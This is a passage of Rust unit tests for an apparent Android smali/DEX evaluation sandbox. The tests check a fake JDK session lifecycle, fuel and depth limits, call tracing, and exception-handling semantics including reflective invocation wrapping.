            pkg: "com.acme.demo".to_owned(),
            strings,
            assets,
        };

        let m = find_method(
            p,
            "Ltest/ApkUser;",
            "readAll",
            "(Landroid/content/Context;)Ljava/lang/String;",
        );
        let mut req = base_req(
            m,
            vec![WireValue::Unknown {
                ty: "Landroid/content/Context;".into(),
                receiver: false,
            }],
        );
        req.mocks.push(EvalMock {
            member: MemberRef::new("Ltest/ApkUser;", "nativeSecret", "()Ljava/lang/String;"),
            return_value: WireValue::string("MOCKED_KEY"),
        });

        // Without JdkSession: AssetManager.open uses local pure-Rust Obj::ByteArrayStream!
        let resp = eval_sandbox(p, &lift, None, Some(&ctx), &req);
        assert_eq!(resp.status, EvalStatus::Returned, "{resp:?}");
        assert_eq!(
            wire_text(resp.value.as_ref().unwrap()),
            "MOCKED_KEY|com.acme.demo|res-one|res-two|ABCD"
        );

        // With JdkSession active: AssetManager.open uses local pure-Rust Obj::ByteArrayStream
        // (zero IPC roundtrips, accurate in-place byte[] read mutation, and O(actual) fuel
        // charging) and only uploads to JdkSession lazily if passed to a remote wrapper stream.
        let session = FakeJdkSession::new();
        let m_bytes = find_method(
            p,
            "Ltest/ApkUser;",
            "readAssetByteByByte",
            "(Landroid/content/Context;)Ljava/lang/String;",
        );
        let mut req_sess = base_req(
            m_bytes,
            vec![WireValue::Unknown {
                ty: "Landroid/content/Context;".into(),
                receiver: false,
            }],
        );
        req_sess.use_jdk_helper = true;
        let resp2 = eval_sandbox(p, &lift, Some(&session), Some(&ctx), &req_sess);
        assert_eq!(resp2.status, EvalStatus::Returned, "{resp2:?}");
        assert_eq!(wire_text(resp2.value.as_ref().unwrap()), "ABCD");
        assert_eq!(session.opens(), 0);
        assert_eq!(session.closes(), 0);
    })
    .expect("smali test ran");
}

// =========================================================================
// 5. Fake in-memory JdkSession: Obj::Remote lifecycle, SessionReply::Threw
//    caught by DEX try/catch, and RAII close_session on normal & OOF exit
// =========================================================================

enum FakeHandle {
    Bits(Vec<u8>),
    Bais { data: Vec<u8>, pos: usize },
    Cipher { fail_on_final: bool },
}

struct FakeJdkSession {
    opens: AtomicUsize,
    closes: AtomicUsize,
    next_session: AtomicU64,
    next_handle: AtomicU64,
    handles: Mutex<HashMap<(u64, u64), FakeHandle>>,
}

impl FakeJdkSession {
    fn new() -> Self {
        Self {
            opens: AtomicUsize::new(0),
            closes: AtomicUsize::new(0),
            next_session: AtomicU64::new(1),
            next_handle: AtomicU64::new(100),
            handles: Mutex::new(HashMap::new()),
        }
    }

    fn opens(&self) -> usize {
        self.opens.load(Ordering::SeqCst)
    }

    fn closes(&self) -> usize {
        self.closes.load(Ordering::SeqCst)
    }

    fn live_handles(&self) -> usize {
        self.handles.lock().unwrap().len()
    }
}

impl JdkSession for FakeJdkSession {
    fn open_session(&self) -> Result<u64, JdkFailure> {
        self.opens.fetch_add(1, Ordering::SeqCst);
        Ok(self.next_session.fetch_add(1, Ordering::SeqCst))
    }

    fn call(&self, session: u64, req: &SessionCall) -> Result<SessionReply, JdkFailure> {
        let mut map = self.handles.lock().unwrap();
        match (
            &*req.member.class,
            &*req.member.name,
            &*req.member.descriptor,
        ) {
            ("Ljava/util/BitSet;", "<init>", "()V") => {
                let id = self.next_handle.fetch_add(1, Ordering::SeqCst);
                map.insert((session, id), FakeHandle::Bits(Vec::new()));
                Ok(SessionReply::Value(SessionValue::Handle {
                    id,
                    class: "Ljava/util/BitSet;".into(),
                }))
            }
            ("Ljava/util/BitSet;", "set", "(I)V") => {
                let Some(SessionValue::Handle { id, .. }) = &req.receiver else {
                    return Ok(SessionReply::Refused("missing handle".into()));
                };
                let Some(SessionValue::Wire(WireValue::Int(b))) = req.args.first() else {
                    return Ok(SessionReply::Refused("missing int".into()));
                };
                if let Some(FakeHandle::Bits(buf)) = map.get_mut(&(session, *id)) {
                    buf.push(*b as u8);
                    Ok(SessionReply::Void)
                } else {
                    Ok(SessionReply::Refused("bad handle".into()))
                }
            }
            ("Ljava/util/BitSet;", "toByteArray", "()[B") => {
                let Some(SessionValue::Handle { id, .. }) = &req.receiver else {
                    return Ok(SessionReply::Refused("missing handle".into()));
                };
                if let Some(FakeHandle::Bits(buf)) = map.get(&(session, *id)) {
                    let signed: Vec<i8> = buf.iter().map(|&b| b as i8).collect();
                    Ok(SessionReply::Value(SessionValue::Wire(WireValue::Array(
                        WireArray::Byte(signed),
                    ))))
                } else {
                    Ok(SessionReply::Refused("bad handle".into()))
                }
            }
            ("Ljava/io/ByteArrayInputStream;", "<init>", "([B)V") => {
                let Some(SessionValue::Wire(WireValue::Array(WireArray::Byte(bytes)))) =
                    req.args.first()
                else {
                    return Ok(SessionReply::Refused("missing bytes".into()));
                };
                let id = self.next_handle.fetch_add(1, Ordering::SeqCst);
                let data: Vec<u8> = bytes.iter().map(|&b| b as u8).collect();
                map.insert((session, id), FakeHandle::Bais { data, pos: 0 });
                Ok(SessionReply::Value(SessionValue::Handle {
                    id,
                    class: "Ljava/io/ByteArrayInputStream;".into(),
                }))
            }
            ("Ljava/io/ByteArrayInputStream;", "read", "()I") => {
                let Some(SessionValue::Handle { id, .. }) = &req.receiver else {
                    return Ok(SessionReply::Refused("missing handle".into()));
                };
                if let Some(FakeHandle::Bais { data, pos }) = map.get_mut(&(session, *id)) {
                    if let Some(&b) = data.get(*pos) {
                        *pos += 1;
                        Ok(SessionReply::Value(SessionValue::Wire(WireValue::Int(
                            i32::from(b),
                        ))))
                    } else {
                        Ok(SessionReply::Value(SessionValue::Wire(WireValue::Int(-1))))
                    }
                } else {
                    Ok(SessionReply::Refused("bad handle".into()))
                }
            }
            (
                "Ljavax/crypto/Cipher;",
                "getInstance",
                "(Ljava/lang/String;)Ljavax/crypto/Cipher;",
            ) => {
                let id = self.next_handle.fetch_add(1, Ordering::SeqCst);
                map.insert(
                    (session, id),
                    FakeHandle::Cipher {
                        fail_on_final: true,
                    },
                );
                Ok(SessionReply::Value(SessionValue::Handle {
                    id,
                    class: "Ljavax/crypto/Cipher;".into(),
                }))
            }
            ("Ljavax/crypto/Cipher;", "doFinal", "([B)[B") => {
                let Some(SessionValue::Handle { id, .. }) = &req.receiver else {
                    return Ok(SessionReply::Refused("missing handle".into()));
                };
                if let Some(FakeHandle::Cipher {
                    fail_on_final: true,
                }) = map.get(&(session, *id))
                {
                    Ok(SessionReply::Threw {
                        class: "Ljavax/crypto/BadPaddingException;".into(),
                        message: Some("Given final block not properly padded".into()),
                    })
                } else {
                    Ok(SessionReply::Refused("bad cipher handle".into()))
                }
            }
            ("Ljava/math/BigDecimal;", "<init>", "(Ljava/lang/String;)V")
            | ("Ljava/math/BigDecimal;", "valueOf", "(J)Ljava/math/BigDecimal;") => {
                Ok(SessionReply::Value(SessionValue::Handle {
                    id: self.next_handle.fetch_add(1, Ordering::SeqCst),
                    class: "Ljava/math/BigDecimal;".into(),
                }))
            }
            ("Ljava/math/BigDecimal;", "toString", "()Ljava/lang/String;") => Ok(
                SessionReply::Value(SessionValue::Wire(WireValue::string("1.50"))),
            ),
            other => Ok(SessionReply::Refused(
                format!("unmocked session call {other:?}").into(),
            )),
        }
    }

    fn close_session(&self, session: u64) -> Result<(), JdkFailure> {
        self.closes.fetch_add(1, Ordering::SeqCst);
        let mut map = self.handles.lock().unwrap();
        map.retain(|&(s, _), _| s != session);
        Ok(())
    }
}

const SESSION_SMALI: &str = r#".class public Ltest/SessionUse;
.super Ljava/lang/Object;

# Multi-call stateful Obj::Remote lifecycle on a class only the helper has.
.method public static buildViaBitSet()Ljava/lang/String;
    .registers 3
    new-instance v0, Ljava/util/BitSet;
    invoke-direct {v0}, Ljava/util/BitSet;-><init>()V
    const/16 v1, 0x48
    invoke-virtual {v0, v1}, Ljava/util/BitSet;->set(I)V
    const/16 v1, 0x49
    invoke-virtual {v0, v1}, Ljava/util/BitSet;->set(I)V
    const/16 v1, 0x21
    invoke-virtual {v0, v1}, Ljava/util/BitSet;->set(I)V
    invoke-virtual {v0}, Ljava/util/BitSet;->toByteArray()[B
    move-result-object v1
    new-instance v2, Ljava/lang/String;
    invoke-direct {v2, v1}, Ljava/lang/String;-><init>([B)V
    return-object v2
.end method

# SessionReply::Threw (BadPaddingException) caught by DEX GeneralSecurityException handler.
.method public static catchSessionThrow()Ljava/lang/String;
    .registers 3
    :try_start
    const-string v0, "RSA"
    invoke-static {v0}, Ljavax/crypto/Cipher;->getInstance(Ljava/lang/String;)Ljavax/crypto/Cipher;
    move-result-object v0
    const/4 v1, 0x2
    new-array v1, v1, [B
    invoke-virtual {v0, v1}, Ljavax/crypto/Cipher;->doFinal([B)[B
    move-result-object v1
    const-string v0, "ok"
    return-object v0
    :try_end
    .catch Ljava/security/GeneralSecurityException; {:try_start .. :try_end} :handler
    :handler
    move-exception v0
    invoke-virtual {v0}, Ljava/lang/Throwable;->getMessage()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method

# Opens a remote handle, then enters an infinite loop so fuel runs out.
.method public static openThenExhaustFuel()I
    .registers 2
    new-instance v0, Ljava/util/BitSet;
    invoke-direct {v0}, Ljava/util/BitSet;-><init>()V
    const/16 v1, 0x41
    invoke-virtual {v0, v1}, Ljava/util/BitSet;->set(I)V
    :spin
    add-int/lit8 v1, v1, 0x1
    goto :spin
.end method
"#;

#[test]
fn sandbox_jdk_session_lifecycle_caught_throw_and_raii_cleanup() {
    with_smali(&[("SessionUse.smali", SESSION_SMALI)], |p| {
        let lift = lift_fn(p);

        // 1. Multi-call Obj::Remote lifecycle + RAII close on normal return.
        let session = FakeJdkSession::new();
        let m_bits = find_method(
            p,
            "Ltest/SessionUse;",
            "buildViaBitSet",
            "()Ljava/lang/String;",
        );
        let mut req = base_req(m_bits, vec![]);
        req.use_jdk_helper = true;
        let resp = eval_sandbox(p, &lift, Some(&session), None, &req);
        assert_eq!(resp.status, EvalStatus::Returned, "{resp:?}");
        assert_eq!(wire_text(resp.value.as_ref().unwrap()), "HI!");
        assert_eq!(session.opens(), 1);
        assert_eq!(session.closes(), 1);
        assert_eq!(session.live_handles(), 0);

        // 2. SessionReply::Threw caught by DEX try/catch (subtype GeneralSecurityException).
        let session2 = FakeJdkSession::new();
        let m_throw = find_method(
            p,
            "Ltest/SessionUse;",
            "catchSessionThrow",
            "()Ljava/lang/String;",
        );
        let mut req2 = base_req(m_throw, vec![]);
        req2.use_jdk_helper = true;
        let resp2 = eval_sandbox(p, &lift, Some(&session2), None, &req2);
        assert_eq!(resp2.status, EvalStatus::Returned, "{resp2:?}");
        assert_eq!(
            wire_text(resp2.value.as_ref().unwrap()),
            "Given final block not properly padded"
        );
        assert_eq!(session2.opens(), 1);
        assert_eq!(session2.closes(), 1);
        assert_eq!(session2.live_handles(), 0);

        // 3. Fuel exhaustion STILL closes the open session via RAII Drop guard!
        let session3 = FakeJdkSession::new();
        let m_oof = find_method(p, "Ltest/SessionUse;", "openThenExhaustFuel", "()I");
        let mut req3 = base_req(m_oof, vec![]);
        req3.use_jdk_helper = true;
        req3.max_fuel = 1_000;
        let resp3 = eval_sandbox(p, &lift, Some(&session3), None, &req3);
        assert_eq!(resp3.status, EvalStatus::Refused, "{resp3:?}");
        assert!(
            resp3
                .refusal
                .as_deref()
                .is_some_and(|r| r.contains("budget")),
            "expected budget refusal, got {:?}",
            resp3.refusal
        );
        assert_eq!(session3.opens(), 1);
        assert_eq!(session3.closes(), 1, "RAII must close session on OOF");
        assert_eq!(session3.live_handles(), 0);
    })
    .expect("smali test ran");
}

// =========================================================================
// 6. Call Tracing (bounded) & Strict Depth / Fuel Limits
// =========================================================================

const TRACE_DEPTH_SMALI: &str = r".class public Ltest/TraceDepth;
.super Ljava/lang/Object;

.method public static leaf(I)I
    .registers 2
    add-int/lit8 v0, p0, 0x1
    return v0
.end method

.method public static loopCalls(I)I
    .registers 4
    const/4 v0, 0x0
    const/4 v1, 0x0
    :loop
    if-ge v1, p0, :done
    invoke-static {v1}, Ltest/TraceDepth;->leaf(I)I
    move-result v2
    add-int/2addr v0, v2
    add-int/lit8 v1, v1, 0x1
    goto :loop
    :done
    return v0
.end method

.method public static recurse(I)I
    .registers 2
    if-gtz p0, :go
    const/4 v0, 0x0
    return v0
    :go
    add-int/lit8 v0, p0, -0x1
    invoke-static {v0}, Ltest/TraceDepth;->recurse(I)I
    move-result v0
    add-int/lit8 v0, v0, 0x1
    return v0
.end method
";

#[test]
fn sandbox_call_tracing_is_bounded_and_depth_is_enforced() {
    with_smali(&[("TraceDepth.smali", TRACE_DEPTH_SMALI)], |p| {
        let lift = lift_fn(p);

        // 1. Default trace limit (8,192) records all 601 calls without truncating at 512,
        //    and explicit TraceConfig::limit caps cleanly when requested.
        assert_eq!(MAX_TRACE_ENTRIES, DEFAULT_TRACE_LIMIT);
        assert_eq!(DEFAULT_TRACE_LIMIT, 8_192);
        let m_loop = find_method(p, "Ltest/TraceDepth;", "loopCalls", "(I)I");
        let mut req = base_req(m_loop, vec![WireValue::Int(600)]);
        req.trace_calls = true;
        let resp: EvalResponse = eval_sandbox(p, &lift, None, None, &req);
        assert_eq!(resp.status, EvalStatus::Returned, "{resp:?}");
        assert_eq!(resp.value, Some(WireValue::Int(600 * 601 / 2)));
        assert_eq!(resp.trace.len(), 601);
        assert_eq!(&*resp.trace[0].method, "Ltest/TraceDepth;->loopCalls(I)I");
        assert_eq!(resp.trace[0].depth, 0);
        assert_eq!(&*resp.trace[0].args_summary, "600");
        assert_eq!(&*resp.trace[1].method, "Ltest/TraceDepth;->leaf(I)I");
        assert_eq!(resp.trace[1].depth, 1);
        assert_eq!(&*resp.trace[1].args_summary, "0");
        assert_eq!(&*resp.trace[1].outcome, "= 1");
        assert!(resp.fuel_used > 0 && resp.fuel_used <= req.max_fuel);

        let capped = eval_sandbox_report(
            p,
            &lift,
            None,
            None,
            SandboxRequest::new(req.clone()).with_trace(TraceConfig {
                limit: Some(50),
                ..TraceConfig::default()
            }),
        );
        assert_eq!(capped.response.status, EvalStatus::Returned, "{capped:?}");
        assert_eq!(capped.response.trace.len(), 50);

        // 2. Depth enforcement: recursion depth 25 succeeds with max_depth=32, refuses with max_depth=8.
        let m_rec = find_method(p, "Ltest/TraceDepth;", "recurse", "(I)I");
        let mut req_ok = base_req(m_rec, vec![WireValue::Int(25)]);
        req_ok.max_depth = 32;
        let resp_ok = eval_sandbox(p, &lift, None, None, &req_ok);
        assert_eq!(resp_ok.status, EvalStatus::Returned, "{resp_ok:?}");
        assert_eq!(resp_ok.value, Some(WireValue::Int(25)));

        let mut req_deep = base_req(m_rec, vec![WireValue::Int(25)]);
        req_deep.max_depth = 8;
        let resp_deep = eval_sandbox(p, &lift, None, None, &req_deep);
        assert_eq!(resp_deep.status, EvalStatus::Refused, "{resp_deep:?}");
        assert!(
            resp_deep
                .refusal
                .as_deref()
                .is_some_and(|r| r.contains("depth")),
            "expected depth refusal, got {:?}",
            resp_deep.refusal
        );
    })
    .expect("smali test ran");
}

// =========================================================================
// 7. Custom Program Exception Subclass (fields + getMessage + catch)
// =========================================================================

const CUSTOM_EX_SMALI: &str = r#".class public Ltest/CustomEx;
.super Ljava/lang/Exception;

.field public code:I

.method public constructor <init>(Ljava/lang/String;I)V
    .registers 3
    invoke-direct {p0, p1}, Ljava/lang/Exception;-><init>(Ljava/lang/String;)V
    iput p2, p0, Ltest/CustomEx;->code:I
    return-void
.end method

.method public static throwCustom()V
    .registers 3
    new-instance v0, Ltest/CustomEx;
    const-string v1, "custom-err"
    const/16 v2, 0x194
    invoke-direct {v0, v1, v2}, Ltest/CustomEx;-><init>(Ljava/lang/String;I)V
    throw v0
.end method

.method public static catchCustom()Ljava/lang/String;
    .registers 3
    :try_start
    invoke-static {}, Ltest/CustomEx;->throwCustom()V
    :try_end
    .catch Ljava/lang/Exception; {:try_start .. :try_end} :handler
    const-string v0, "none"
    return-object v0
    :handler
    move-exception v0
    check-cast v0, Ltest/CustomEx;
    iget v1, v0, Ltest/CustomEx;->code:I
    new-instance v2, Ljava/lang/StringBuilder;
    invoke-direct {v2}, Ljava/lang/StringBuilder;-><init>()V
    invoke-virtual {v0}, Ljava/lang/Throwable;->getMessage()Ljava/lang/String;
    move-result-object v0
    invoke-virtual {v2, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    const-string v0, ":"
    invoke-virtual {v2, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v2, v1}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method
"#;

#[test]
fn custom_program_exception_subclass_carries_fields_and_message() {
    with_smali(&[("CustomEx.smali", CUSTOM_EX_SMALI)], |p| {
        let lift = lift_fn(p);
        let m = find_method(p, "Ltest/CustomEx;", "catchCustom", "()Ljava/lang/String;");
        let resp = eval_sandbox(p, &lift, None, None, &base_req(m, vec![]));
        assert_eq!(resp.status, EvalStatus::Returned, "{resp:?}");
        assert_eq!(wire_text(resp.value.as_ref().unwrap()), "custom-err:404");
    })
    .expect("smali test ran");
}

// =========================================================================
// 8. C5 — Fabricated Runtime Exception Messages Refused in PureFold
// =========================================================================

const C5_SMALI: &str = r#".class public Ltest/C5Msg;
.super Ljava/lang/Object;

.method public static charAtMsg()Ljava/lang/String;
    .registers 3
    const-string v0, "a"
    const/4 v1, 0x5
    :try_start
    invoke-virtual {v0, v1}, Ljava/lang/String;->charAt(I)C
    move-result v2
    :try_end
    .catch Ljava/lang/StringIndexOutOfBoundsException; {:try_start .. :try_end} :handler
    const-string v0, "ok"
    return-object v0
    :handler
    move-exception v0
    invoke-virtual {v0}, Ljava/lang/Throwable;->getMessage()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method

.method public static charAtToString()Ljava/lang/String;
    .registers 3
    const-string v0, "a"
    const/4 v1, 0x5
    :try_start
    invoke-virtual {v0, v1}, Ljava/lang/String;->charAt(I)C
    move-result v2
    :try_end
    .catch Ljava/lang/StringIndexOutOfBoundsException; {:try_start .. :try_end} :handler
    const-string v0, "ok"
    return-object v0
    :handler
    move-exception v0
    invoke-virtual {v0}, Ljava/lang/Throwable;->toString()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method

.method public static charAtValueOf()Ljava/lang/String;
    .registers 3
    const-string v0, "a"
    const/4 v1, 0x5
    :try_start
    invoke-virtual {v0, v1}, Ljava/lang/String;->charAt(I)C
    move-result v2
    :try_end
    .catch Ljava/lang/StringIndexOutOfBoundsException; {:try_start .. :try_end} :handler
    const-string v0, "ok"
    return-object v0
    :handler
    move-exception v0
    invoke-static {v0}, Ljava/lang/String;->valueOf(Ljava/lang/Object;)Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method

.method public static charAtWrappedCauseMsg()Ljava/lang/String;
    .registers 3
    const-string v0, "a"
    const/4 v1, 0x5
    :try_start
    invoke-virtual {v0, v1}, Ljava/lang/String;->charAt(I)C
    move-result v2
    :try_end
    .catch Ljava/lang/StringIndexOutOfBoundsException; {:try_start .. :try_end} :handler
    const-string v0, "ok"
    return-object v0
    :handler
    move-exception v0
    new-instance v1, Ljava/lang/Exception;
    invoke-direct {v1, v0}, Ljava/lang/Exception;-><init>(Ljava/lang/Throwable;)V
    invoke-virtual {v1}, Ljava/lang/Throwable;->getMessage()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method

.method public static charAtCaughtLiteral()Ljava/lang/String;
    .registers 3
    const-string v0, "a"
    const/4 v1, 0x5
    :try_start
    invoke-virtual {v0, v1}, Ljava/lang/String;->charAt(I)C
    move-result v2
    :try_end
    .catch Ljava/lang/StringIndexOutOfBoundsException; {:try_start .. :try_end} :handler
    const-string v0, "ok"
    return-object v0
    :handler
    move-exception v0
    const-string v0, "caught"
    return-object v0
.end method
"#;

#[test]
fn c5_runtime_exception_message_refused_in_pure_fold_but_caught_control_flow_folds() {
    with_smali(&[("C5Msg.smali", C5_SMALI)], |p| {
        let lift = lift_fn(p);
        let facts = EvalFacts::new();
        let opts = DeobfOptions {
            min_sdk: 21,
            ..DeobfOptions::default()
        };
        let cx = EvalCx {
            program: p,
            facts: &facts,
            opts: &opts,
            lift: &lift,
        };
        let mut ev = Evaluator::new(cx);

        for name in [
            "charAtMsg",
            "charAtToString",
            "charAtValueOf",
            "charAtWrappedCauseMsg",
        ] {
            let m = find_method(p, "Ltest/C5Msg;", name, "()Ljava/lang/String;");
            let call = RootCall {
                site: m,
                kind: InvokeKind::Static,
                method: m,
                args: vec![],
            };
            let err = ev
                .call(&call, &mut Fuel::new(200_000))
                .result
                .expect_err(&format!("{name} must refuse in PureFold"));
            assert_eq!(err.reason, Reason::Unmodelled, "{name}: {err:?}");
        }

        // Control-flow catch without observing runtime message STILL folds in PureFold!
        let m_lit = find_method(
            p,
            "Ltest/C5Msg;",
            "charAtCaughtLiteral",
            "()Ljava/lang/String;",
        );
        let out = ev.call(
            &RootCall {
                site: m_lit,
                kind: InvokeKind::Static,
                method: m_lit,
                args: vec![],
            },
            &mut Fuel::new(200_000),
        );
        let Ok(Returned::Value { value, .. }) = out.result else {
            panic!("charAtCaughtLiteral should fold in PureFold: {out:?}");
        };
        assert_eq!(wire_text(&value), "caught");

        // In Sandbox mode, diagnostic runtime message is returned normally.
        let m_msg = find_method(p, "Ltest/C5Msg;", "charAtMsg", "()Ljava/lang/String;");
        let resp = eval_sandbox(p, &lift, None, None, &base_req(m_msg, vec![]));
        assert_eq!(resp.status, EvalStatus::Returned, "{resp:?}");
        assert_eq!(wire_text(resp.value.as_ref().unwrap()), "charAt index");
    })
    .expect("smali test ran");
}

// =========================================================================
// 9. C6 — Method.invoke & Constructor.newInstance Wrap in InvocationTargetException
// =========================================================================

const C6_SMALI: &str = r#".class public Ltest/ReflectIte;
.super Ljava/lang/Object;

.method public constructor <init>()V
    .registers 3
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V
    const/4 v0, 0x1
    const/4 v1, 0x0
    div-int v0, v0, v1
    return-void
.end method

.method public static boom()I
    .registers 2
    const/4 v0, 0x1
    const/4 v1, 0x0
    div-int v0, v0, v1
    return v0
.end method

.method public static invokeCatchesIte()Ljava/lang/String;
    .registers 4
    const-class v0, Ltest/ReflectIte;
    const-string v1, "boom"
    const/4 v2, 0x0
    new-array v2, v2, [Ljava/lang/Class;
    invoke-virtual {v0, v1, v2}, Ljava/lang/Class;->getDeclaredMethod(Ljava/lang/String;[Ljava/lang/Class;)Ljava/lang/reflect/Method;
    move-result-object v0
    const/4 v1, 0x0
    const/4 v2, 0x0
    new-array v2, v2, [Ljava/lang/Object;
    :try_start
    invoke-virtual {v0, v1, v2}, Ljava/lang/reflect/Method;->invoke(Ljava/lang/Object;[Ljava/lang/Object;)Ljava/lang/Object;
    :try_end
    .catch Ljava/lang/ArithmeticException; {:try_start .. :try_end} :arith
    .catch Ljava/lang/reflect/InvocationTargetException; {:try_start .. :try_end} :ite
    const-string v0, "NO_THROW"
    return-object v0
    :arith
    move-exception v0
    const-string v0, "UNWRAPPED"
    return-object v0
    :ite
    move-exception v0
    const-string v0, "WRAPPED"
    return-object v0
.end method

.method public static invokeUnwrapsTargetAndCause()Ljava/lang/String;
    .registers 4
    const-class v0, Ltest/ReflectIte;
    const-string v1, "boom"
    const/4 v2, 0x0
    new-array v2, v2, [Ljava/lang/Class;
    invoke-virtual {v0, v1, v2}, Ljava/lang/Class;->getDeclaredMethod(Ljava/lang/String;[Ljava/lang/Class;)Ljava/lang/reflect/Method;
    move-result-object v0
    const/4 v1, 0x0
    const/4 v2, 0x0
    new-array v2, v2, [Ljava/lang/Object;
    :try_start
    invoke-virtual {v0, v1, v2}, Ljava/lang/reflect/Method;->invoke(Ljava/lang/Object;[Ljava/lang/Object;)Ljava/lang/Object;
    :try_end
    .catch Ljava/lang/reflect/InvocationTargetException; {:try_start .. :try_end} :ite
    const-string v0, "NO_THROW"
    return-object v0
    :ite
    move-exception v0
    invoke-virtual {v0}, Ljava/lang/reflect/InvocationTargetException;->getTargetException()Ljava/lang/Throwable;
    move-result-object v1
    invoke-virtual {v0}, Ljava/lang/Throwable;->getCause()Ljava/lang/Throwable;
    move-result-object v2
    if-eq v1, v2, :same
    const-string v0, "MISMATCH"
    return-object v0
    :same
    instance-of v3, v1, Ljava/lang/ArithmeticException;
    if-eqz v3, :wrong
    const-string v0, "TARGET_ARITH"
    return-object v0
    :wrong
    const-string v0, "WRONG_CAUSE"
    return-object v0
.end method

.method public static ctorCatchesIte()Ljava/lang/String;
    .registers 3
    const-class v0, Ltest/ReflectIte;
    const/4 v1, 0x0
    new-array v1, v1, [Ljava/lang/Class;
    invoke-virtual {v0, v1}, Ljava/lang/Class;->getDeclaredConstructor([Ljava/lang/Class;)Ljava/lang/reflect/Constructor;
    move-result-object v0
    const/4 v1, 0x0
    new-array v1, v1, [Ljava/lang/Object;
    :try_start
    invoke-virtual {v0, v1}, Ljava/lang/reflect/Constructor;->newInstance([Ljava/lang/Object;)Ljava/lang/Object;
    :try_end
    .catch Ljava/lang/ArithmeticException; {:try_start .. :try_end} :arith
    .catch Ljava/lang/reflect/InvocationTargetException; {:try_start .. :try_end} :ite
    const-string v0, "NO_THROW"
    return-object v0
    :arith
    move-exception v0
    const-string v0, "UNWRAPPED"
    return-object v0
    :ite
    move-exception v0
    const-string v0, "WRAPPED_CTOR"
    return-object v0
.end method
"#;

#[test]
fn c6_reflective_invoke_and_new_instance_wrap_in_invocation_target_exception() {
    with_smali(&[("ReflectIte.smali", C6_SMALI)], |p| {
        let lift = lift_fn(p);
        let facts = EvalFacts::new();
        let opts = DeobfOptions {
            min_sdk: 21,
            fold_reflective_bridges: true,
            ..DeobfOptions::default()
        };
        let cx = EvalCx {
            program: p,
            facts: &facts,
            opts: &opts,
            lift: &lift,
        };
        let mut ev = Evaluator::new(cx);

        for (name, expected) in [
            ("invokeCatchesIte", "WRAPPED"),
            ("invokeUnwrapsTargetAndCause", "TARGET_ARITH"),
            ("ctorCatchesIte", "WRAPPED_CTOR"),
        ] {
            let m = find_method(p, "Ltest/ReflectIte;", name, "()Ljava/lang/String;");
            let out = ev.call(
                &RootCall {
                    site: m,
                    kind: InvokeKind::Static,
                    method: m,
                    args: vec![],
                },
                &mut Fuel::new(200_000),
            );
            let Ok(Returned::Value { value, .. }) = out.result else {
                panic!("{name} failed in PureFold: {out:?}");
            };
            assert_eq!(wire_text(&value), expected, "{name}");

            let resp = eval_sandbox(p, &lift, None, None, &base_req(m, vec![]));
            assert_eq!(
                resp.status,
                EvalStatus::Returned,
                "{name} sandbox: {resp:?}"
            );
            assert_eq!(wire_text(resp.value.as_ref().unwrap()), expected, "{name}");
        }
    })
    .expect("smali test ran");
}

// =========================================================================
// 10. M4 — Stale pending_exception Cleared Across step / invoke / call
// =========================================================================

const M4_SMALI: &str = r".class public Ltest/M4Clear;
.super Ljava/lang/Object;

.method public static throwDivZero()I
    .registers 2
    const/4 v0, 0x1
    const/4 v1, 0x0
    div-int v0, v0, v1
    return v0
.end method

.method public static okConst()I
    .registers 1
    const/16 v0, 0x7
    return v0
.end method
";

#[test]
fn m4_pending_exception_cleared_at_entry_of_invoke_step_and_call() {
    with_smali(&[("M4Clear.smali", M4_SMALI)], |p| {
        let lift = lift_fn(p);
        let facts = EvalFacts::new();
        let opts = DeobfOptions::default();
        let cx = EvalCx {
            program: p,
            facts: &facts,
            opts: &opts,
            lift: &lift,
        };
        let mut ev = Evaluator::new(cx);
        let m_throw = find_method(p, "Ltest/M4Clear;", "throwDivZero", "()I");
        let m_ok = find_method(p, "Ltest/M4Clear;", "okConst", "()I");

        // 1. invoke throws -> sets pending_exception; next invoke clears it.
        ev.begin();
        assert!(
            ev.invoke(
                m_throw,
                InvokeKind::Static,
                m_throw,
                &[],
                &mut Fuel::new(50_000)
            )
            .is_err()
        );
        assert!(ev.pending_exception().is_some());
        let res = ev.invoke(m_ok, InvokeKind::Static, m_ok, &[], &mut Fuel::new(50_000));
        assert!(res.is_ok());
        assert!(ev.pending_exception().is_none());

        // 2. invoke throws -> sets pending_exception; next step clears it.
        assert!(
            ev.invoke(
                m_throw,
                InvokeKind::Static,
                m_throw,
                &[],
                &mut Fuel::new(50_000)
            )
            .is_err()
        );
        assert!(ev.pending_exception().is_some());
        let ir = lift(m_ok, &mut Fuel::new(50_000)).unwrap();
        let inst = ir.block(ir.entry).unwrap().insts[0];
        let mut frame = Frame::new(&ir);
        assert!(
            ev.step(&ir, &mut frame, inst, &mut Fuel::new(50_000))
                .is_ok()
        );
        assert!(ev.pending_exception().is_none());

        // 3. invoke throws -> sets pending_exception; next call (even on memo hit) clears it.
        let root_ok = RootCall {
            site: m_ok,
            kind: InvokeKind::Static,
            method: m_ok,
            args: vec![],
        };
        assert!(ev.call(&root_ok, &mut Fuel::new(50_000)).result.is_ok());
        assert!(
            ev.invoke(
                m_throw,
                InvokeKind::Static,
                m_throw,
                &[],
                &mut Fuel::new(50_000)
            )
            .is_err()
        );
        assert!(ev.pending_exception().is_some());
        assert!(ev.call(&root_ok, &mut Fuel::new(50_000)).result.is_ok());
        assert!(ev.pending_exception().is_none());
    })
    .expect("smali test ran");
}

// =========================================================================
// 11. M5 & M8 — Fail-Closed Unknown Exception Subtype & Superclass Hop Cap
// =========================================================================

const M5_UNKNOWN_SMALI: &str = r#".class public Ltest/MysterySub;
.super Lorg/unknown/ExternalEx;

.method public constructor <init>()V
    .registers 1
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V
    return-void
.end method

.method public static catchUnknownAgainstIo()Ljava/lang/String;
    .registers 2
    :try_start
    new-instance v0, Ltest/MysterySub;
    invoke-direct {v0}, Ltest/MysterySub;-><init>()V
    throw v0
    :try_end
